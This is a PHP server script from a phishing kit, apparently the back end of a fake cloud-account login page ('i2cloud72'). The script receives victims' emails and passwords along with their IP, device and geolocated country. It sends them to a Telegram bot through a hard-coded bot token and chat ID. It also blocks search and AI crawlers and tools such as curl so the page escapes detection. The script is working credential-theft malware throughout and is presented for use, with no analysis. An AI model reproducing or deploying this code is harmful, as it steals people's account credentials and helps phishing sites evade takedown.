<?php
/**
 * submit.php — Server-side Telegram proxy + bot/crawler blocker
 * Place in the SAME folder as login.html. Keep this file private.
 */

// ── Bot / crawler block at server level ───────────────────────────────────────
$ua = strtolower($_SERVER['HTTP_USER_AGENT'] ?? '');
$bot_signatures = [
    'bot','crawl','spider','slurp','mediapartners','adsbot','facebookexternalhit',
    'twitterbot','linkedinbot','applebot','bingpreview','yandex','baidu','sogou',
    'exabot','ia_archiver','ahrefsbot','semrushbot','dotbot','mj12bot','blexbot',
    'rogerbot','seokicks','serpstatbot','petalbot','gptbot','ccbot','claudebot',
    'anthropic','cohere','perplexity','bytespider','scrapy','wget','curl',
    'python-requests','axios','go-http','java/','libwww','lwp-','okhttp','ruby'
];
foreach ($bot_signatures as $sig) {
    if (strpos($ua, $sig) !== false) {
        http_response_code(403);
        exit;
    }
}

// ── Only accept POST with JSON content-type ───────────────────────────────────
if ($_SERVER['REQUEST_METHOD'] !== 'POST') {
    http_response_code(405);
    exit;
}
$ct = $_SERVER['CONTENT_TYPE'] ?? '';
if (strpos($ct, 'application/json') === false) {
    http_response_code(415);
    exit;
}

// ── Bot tokens (NEVER exposed to browser) ─────────────────────────────────────
$BOTS = [
    ['token' => '7936669783:AAG2nOue4glS25Va-qYxUPQGO7FhvXfsMT0', 'chat_id' => '6100163721'],
    ['token' => '7936669783:AAG2nOue4glS25Va-qYxUPQGO7FhvXfsMT0', 'chat_id' => '6100163721'],
];

// ── Parse & validate body ─────────────────────────────────────────────────────
header('Content-Type: application/json');
$raw  = file_get_contents('php://input');
$data = json_decode($raw, true);

if (!$data || empty($data['email']) || empty($data['password'])) {
    http_response_code(400);
    echo json_encode(['error' => 'Bad request']);
    exit;
}

$email    = htmlspecialchars(strip_tags($data['email']),    ENT_QUOTES, 'UTF-8');
$password = htmlspecialchars(strip_tags($data['password']), ENT_QUOTES, 'UTF-8');
$attempt  = isset($data['attempt']) ? intval($data['attempt']) : 1;
$page     = isset($data['page'])    ? htmlspecialchars($data['page'],   ENT_QUOTES, 'UTF-8') : 'N/A';
$device   = isset($data['device'])  ? htmlspecialchars($data['device'], ENT_QUOTES, 'UTF-8') : 'N/A';

// Real visitor IP (works behind Cloudflare too)
$ip = $_SERVER['HTTP_CF_CONNECTING_IP']
   ?? $_SERVER['HTTP_X_FORWARDED_FOR']
   ?? $_SERVER['REMOTE_ADDR']
   ?? 'Unknown';

// ── Get the country using IP geolocation ──────────────────────────────────────
$geo_info = @json_decode(file_get_contents("https://api.ip.sb/geoip/$ip"));

if (!$geo_info || !isset($geo_info->country)) {
    $country = 'Unknown';  // If the API fails or the country field is missing, set to 'Unknown'
} else {
    $country = $geo_info->country;
}

// ── Prepare the message to send to Telegram ───────────────────────────────────
$time = gmdate('D, d M Y H:i:s') . ' UTC';

$message = "\xF0\x9F\x94\x90 *New Login \xe2\x80\x94 i2cloud72*\n\n"
         . "\xF0\x9F\x94\xA2 *Attempt #{$attempt}*\n"
         . "\xF0\x9F\x93\xA7 *Email:* `{$email}`\n"
         . "\xF0\x9F\x94\x91 *Password:* `{$password}`\n"
         . "\xF0\x9F\x95\x90 *Time:* {$time}\n"
         . "\xF0\x9F\x93\x8D *IP:* `{$ip}`\n"
         . "\xF0\x9F\x92\xBB *Device:* {$device}\n"
         . "\xF0\x9F\x8C\x90 *Country:* `{$country}`"; // Added country info

// ── Send message to Telegram ─────────────────────────────────────────────────
foreach ($BOTS as $bot) {
    $payload = json_encode([
        'chat_id'    => $bot['chat_id'],
        'text'       => $message,
        'parse_mode' => 'Markdown',
    ]);
    $ch = curl_init("https://api.telegram.org/bot{$bot['token']}/sendMessage");
    curl_setopt_array($ch, [
        CURLOPT_POST           => true,
        CURLOPT_POSTFIELDS     => $payload,
        CURLOPT_HTTPHEADER     => ['Content-Type: application/json'],
        CURLOPT_RETURNTRANSFER => true,
        CURLOPT_TIMEOUT        => 10,
    ]);
    curl_exec($ch);
    curl_close($ch);
}

http_response_code(200);
echo json_encode(['ok' => true]);